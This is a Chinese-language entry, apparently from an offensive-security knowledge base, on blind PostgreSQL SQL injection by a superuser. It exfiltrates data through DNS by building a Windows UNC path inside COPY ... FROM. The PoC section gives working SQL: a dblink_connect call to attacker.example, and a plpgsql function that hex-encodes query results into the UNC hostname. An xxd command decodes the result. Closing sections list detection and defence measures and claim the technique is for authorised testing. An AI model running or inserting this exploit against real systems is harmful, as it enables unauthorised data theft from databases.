---
id: web-generic-sqli-postgres-copy-from-unc-dns-oob-exfil
title: PostgreSQL 超管盲注 DNS 带外：dblink_connect 验证出网后，用 COPY ... FROM 的 Windows UNC 路径把 hex 数据拼进主机名，触发 DNS 解析带出
type: scenario
domain: web
path: web/generic/sqli
technique: postgres-copy-from-unc-dns-oob-exfil
tags:
- sqli
- postgresql
- oob
- dns
- exfiltration
- copy-from
- dblink
- superuser
- windows
- blind
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:36+08:00'
  notes: 已对照原文与图 26-27 核对 dblink_connect 检测、plpgsql temp_function 拼 COPY FROM UNC 主机名与 hex 还原(postgres)；superuser 与 Windows 主机前提与原文一致。
url: /docs/web/generic/sqli/web-generic-sqli-postgres-copy-from-unc-dns-oob-exfil/
draft: false
kb_aliases:
- PostgreSQL COPY FROM UNC 外带
- Postgres DNS 带外 COPY
- dblink_connect 检测 DNS
- plpgsql temp_function 外带
- COPY table_output FROM UNC
- Postgres UNC 路径 外带
---

## 一句话结论

PostgreSQL 盲注且账号为 superuser 时，可先用 `CREATE EXTENSION dblink; SELECT dblink_connect('host=<攻击者域> ...')` 让数据库去连攻击者主机、从 DNS 日志确认能出网；再用 `CREATE OR REPLACE FUNCTION` 定义 plpgsql 函数，在函数里把 `encode(convert_to(concat(user,'     '),'UTF8'),'hex')` 等查询结果拼进动态 `COPY table_output(content) FROM E'\\\\<hex>.<攻击者域>\\foobar.txt'`；在 Windows 数据库主机上该 UNC 路径的主机名会被 DNS 解析，查询名 `<hex>.<攻击者域>` 即数据，攻击端 `echo "0x<hex>" | xxd -r -p` 还原（示例解出 `postgres`）。

## 原理

- `dblink_connect('host=HOST user=... password=... dbname=...')` 用 libpq 连接串让数据库向 `HOST` 发起 PostgreSQL 连接；连接前必须解析主机名，主机名里的数据就随 DNS 查询发到攻击者的权威 DNS。原文先用它做「能否 DNS 出网」的检测（连接报 `could not translate host name` 等错误无妨，解析已经发生）。`CREATE EXTENSION dblink` 需 superuser。
- `COPY table_output(content) FROM '<path>'` 由数据库服务端进程按操作系统路径打开文件并导表。只在 **Windows 数据库主机**上，`\\<host>\<share>\file` 的 UNC 路径会让系统先对 `<host>` 做 DNS 解析（Linux 上只是本地文件路径，不会解析 UNC）。
- 动态拼接：`COPY ... FROM` 的文件名不能直接写表达式，所以原文在 `temp_function()`（`SECURITY DEFINER`）里把 `query_result`（hex 串）用 `||` 拼进 `exec_cmd := E'COPY table_output(content) FROM E\'\\\\\\\\'||query_result||E'.<攻击者域>\\\\foobar.txt\''`，再 `EXECUTE exec_cmd;` —— 动态 SQL 里的 `E'\\\\'` 最终变成 UNC 前导 `\\`，`E'\\\\foobar'` 变成 `\foobar.txt`。
- 为什么成立：与 Oracle/MySQL 的 UNC 路径外带同源——把数据塞进需要名称解析的「主机名」位置，由数据库服务端触发 DNS，脱离应用回显，只需数据库主机出站 DNS 可达；`COPY FROM` 找不到文件报错不影响 DNS 已发出。
- 限制与边界：`CREATE EXTENSION dblink`、`COPY FROM` 文件都需要 superuser（原文限制条件）；`concat(user,'     ')` 加空格是为了凑十六进制长度/可读性，DNS 单标签 ≤ 63 字节、总长 ≤ 253，过长数据要 `substr` 分段；DNS 是明文且经缓存；数据库主机为 Linux 或出站 DNS 被禁时失效。

## 触发条件

- 存在 PostgreSQL SQL 注入，可执行多条语句/建函数（原文在 psql 控制台演示）。
- 数据库账号为 superuser（能 `CREATE EXTENSION dblink` 和 `COPY ... FROM`）。
- 数据库主机为 Windows（UNC 路径才会走名称解析）。
- 数据库主机可出站 DNS 到攻击者域名，攻击者有 DNS 日志/自建权威 DNS。

## 利用步骤

1. 验证 DNS 出网：`CREATE EXTENSION dblink;` 然后 `SELECT dblink_connect('host=test.<攻击者域> user=postgres password=password dbname=dvdrental');`，即便报错，DNS 日志看到 `test.<攻击者域>` 即确认。
2. 建表与函数：把查询结果转 hex 赋给 `query_result`，在函数内拼 `exec_cmd` 并 `EXECUTE`（见 PoC）。
3. `SELECT temp_function();` 触发，在 DNS 日志读到 `<hex>.<攻击者域>`，`echo "0x<hex>" | xxd -r -p` 还原。
4. 换子查询（库名、表名、字段值）重复带出；长数据 `substr` 分段。

## PoC

```sql
-- 1) 验证能否 DNS 出网（连接失败没关系，DNS 查询已发出）
CREATE EXTENSION dblink;
SELECT dblink_connect('host=test.attacker.example user=postgres password=password dbname=dvdrental');

-- 2) 用 COPY ... FROM 的 UNC 路径主机名带出
DROP TABLE IF EXISTS table_output;
CREATE TABLE table_output(content text);
CREATE OR REPLACE FUNCTION temp_function()
RETURNS VOID AS $$
DECLARE exec_cmd TEXT;
DECLARE query_result TEXT;
BEGIN
    SELECT INTO query_result (SELECT encode(convert_to(concat(user,'     '), 'UTF8'),'hex'));
    exec_cmd := E'COPY table_output(content) FROM E\'\\\\\\\\'||query_result||E'.attacker.example\\\\foobar.txt\'';
    EXECUTE exec_cmd;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;
SELECT temp_function();
```

```bash
# 攻击者 DNS 日志里读到 706f7374677265732020202020.attacker.example
echo "0x706f7374677265732020202020" | xxd -r -p    # -> "postgres     "
```

说明：仅用于授权测试；要求 superuser 且数据库主机为 Windows。

## 变体与关联

- [[web-generic-sqli-postgres-dblink-connect-oob-user-param-exfil]]（同样用 `dblink_connect`，但把数据放进连接串 `user=` 参数、自建 PostgreSQL 监听读明文，不依赖 Windows UNC）。
- [[web-generic-sqli-postgres-copy-to-program-rce]]（PostgreSQL `COPY ... TO PROGRAM` 命令执行/文件读取，同为超管能力下的 `COPY` 滥用）。
- [[web-generic-sqli-dnslog-oob-exfiltration]]（MySQL `LOAD_FILE` UNC、MSSQL `xp_cmdshell ping`、Oracle `utl_inaddr` 的 DNS 外带）、[[web-generic-sqli-mssql-xp-dirtree-dns-oob-exfil]]（MSSQL `xp_dirtree` 的 UNC 主机名外带）。
- 变体：Windows 上 `COPY ... FROM '\\<hex>.<域>\x'` 的 UNC 主机名位置可换其他会触发名称解析的路径参数；不能用 `COPY` 时退回 `dblink`/`postgres_fdw` 连接串或 DNS 日志探测。
- 边界：superuser、Windows 主机、出站 DNS 三者缺一不可。

## 检测与防御

- 检测：PostgreSQL 日志出现 `CREATE EXTENSION dblink`、`dblink_connect`、`COPY ... FROM E'\\\\...'` 或含 hex 长串的 UNC 路径；数据库主机向陌生域名的 DNS 查询（子域为 hex/用户名片段）；`pg_stat_activity` 中短时大量 temp_function/临时表操作。
- 防御：参数化查询；账号最小权限、限制 superuser；`shared_preload_libraries`/扩展白名单禁止 dblink；数据库主机出站 DNS 走受信解析器并审计；Windows 数据库主机限制 SMB 出站。
